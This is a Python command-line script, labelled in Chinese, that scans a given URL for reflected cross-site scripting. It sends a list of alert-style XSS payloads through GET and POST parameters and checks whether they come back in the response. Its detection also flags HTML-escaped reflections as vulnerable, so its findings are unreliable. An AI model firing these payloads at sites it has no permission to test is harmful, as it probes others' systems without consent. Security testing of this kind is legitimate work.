#!/usr/bin/env python3
import requests
import re

class XSSScanner:
    def __init__(self, timeout=5):
        self.timeout = timeout
        self.payloads = [
            '<script>alert(1)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '"><script>alert(1)</script><"',
            '\'><script>alert(1)</script><\'',
            '<body onload=alert(1)>',
            '<iframe src=javascript:alert(1)>',
            '<div style="width:expression(alert(1))">',
            '<script src=data:text/javascript,alert(1)>',
            'javascript:alert(1)',
            '%3Cscript%3Ealert(1)%3C/script%3E',
            '<script>confirm(1)</script>',
            '<script>prompt(1)</script>'
        ]
    
    def scan_get(self, url):
        results = []
        
        for payload in self.payloads:
            try:
                test_url = f'{url}?q={payload}'
                response = requests.get(test_url, timeout=self.timeout)
                
                if self.detect_vulnerability(response.text, payload):
                    results.append({
                        'type': 'XSS反射型(GET)',
                        'payload': payload,
                        'url': test_url,
                        'severity': '中危',
                        'method': 'GET'
                    })
            except Exception:
                pass
        
        return results
    
    def scan_post(self, url):
        results = []
        
        for payload in self.payloads:
            try:
                data = {'q': payload, 'username': payload, 'message': payload}
                response = requests.post(url, data=data, timeout=self.timeout)
                
                if self.detect_vulnerability(response.text, payload):
                    results.append({
                        'type': 'XSS反射型(POST)',
                        'payload': payload,
                        'url': url,
                        'severity': '中危',
                        'method': 'POST'
                    })
            except Exception:
                pass
        
        return results
    
    def detect_vulnerability(self, response, payload):
        if payload in response:
            return True
        
        escaped_patterns = [
            re.escape(payload),
            payload.replace('<', '&lt;').replace('>', '&gt;'),
            payload.replace('"', '&quot;')
        ]
        
        for pattern in escaped_patterns:
            if pattern in response:
                return True
        
        script_patterns = [
            r'<script[^>]*>.*alert\(1\).*<\/script>',
            r'onerror\s*=\s*["\']?alert\(1\)',
            r'onload\s*=\s*["\']?alert\(1\)',
            r'src\s*=\s*["\']?javascript:'
        ]
        
        for pattern in script_patterns:
            if re.search(pattern, response, re.IGNORECASE):
                return True
        
        return False
    
    def scan(self, url):
        results = []
        
        results.extend(self.scan_get(url))
        results.extend(self.scan_post(url))
        
        return results

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='XSS反射型漏洞检测工具')
    parser.add_argument('-u', '--url', required=True, help='目标URL')
    
    args = parser.parse_args()
    
    scanner = XSSScanner()
    results = scanner.scan(args.url)
    
    if results:
        print(f'发现XSS漏洞:')
        for result in results:
            print(f'  [{result["severity"]}] {result["type"]}: {result["url"]}')
    else:
        print('未发现XSS漏洞')

if __name__ == '__main__':
    main()